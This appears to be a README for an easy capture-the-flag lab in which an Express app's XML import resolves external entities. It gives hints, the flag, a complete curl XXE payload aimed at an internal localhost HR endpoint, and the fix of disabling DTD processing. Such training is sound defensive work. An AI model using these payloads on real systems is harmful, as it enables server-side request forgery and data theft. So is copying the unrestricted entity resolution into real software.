# SSRF via File Parsing (XXE) — Easy

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Easy — classic direct XXE, entity content reflected in the response

## Objective

DocImporter parses uploaded XML to bulk-import a contact's name. Define
an external entity pointing at the internal HR service and get its
content reflected back as the "imported" name.

Flag: `FLAG{xxe_ssrf_direct_reflection_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12401
```

Visit: `http://localhost:12401`

## Real-World Context

This is one of the most consequential bug classes in enterprise
software, specifically because it's so often the *default* behavior.
Java's `DocumentBuilderFactory`, PHP's `libxml`, Python's `lxml`, and
.NET's `XmlDocument` have all, at various points, resolved external
entities unless a developer explicitly disabled it — meaning any
feature that parses XML you control (SOAP endpoints, SVG uploads,
DOCX/XLSX processing, RSS/Atom ingestion) was a potential SSRF (and
often local-file-read) vector by default, for years, across huge swaths
of the industry. XXE is consistently one of OWASP's most-cited
real-world injection classes for exactly this reason.

## Tools to Use

- **Burp Suite** (Repeater) — send raw XML as the request body
- **curl** — `--data-binary` to post the XML payload directly

## Hints

1. XML lets you declare a `<!DOCTYPE>` with an internal subset defining
   custom entities: `<!ENTITY name SYSTEM "some-uri">`.
2. Once declared, `&name;` anywhere later in the document gets replaced
   with whatever that URI resolves to — including an `http://` URL,
   fetched for real, server-side.
3. Point it at the internal HR service running on this machine
   (`localhost:19401`) and reference the entity inside the `<name>`
   tag your contact import already reads.

## Curl Hints

```bash
curl -s -X POST http://localhost:12401/import-contacts \
  -H "Content-Type: application/xml" \
  --data-binary '<?xml version="1.0"?>
<!DOCTYPE contact [
  <!ENTITY xxe SYSTEM "http://localhost:19401/hr/employee-records">
]>
<contact><name>&xxe;</name></contact>'
```

## What's Actually Happening (read after solving)

```js
async function resolveExternalEntities(xmlText) {
  // finds <!ENTITY name SYSTEM "url">, fetches url for real,
  // substitutes &name; with the result — 🚨 no restriction on url at all
}
```

The parser treats the DOCTYPE's entity declarations as fully trusted
instructions, including fetching arbitrary external resources on the
document author's behalf. The fix is almost always a single
configuration flag — disable DTD processing / external entity
resolution entirely (most modern XML libraries default to this now,
specifically because of this bug class) — since legitimate use cases
for custom DOCTYPE entities in user-submitted documents are vanishingly
rare.
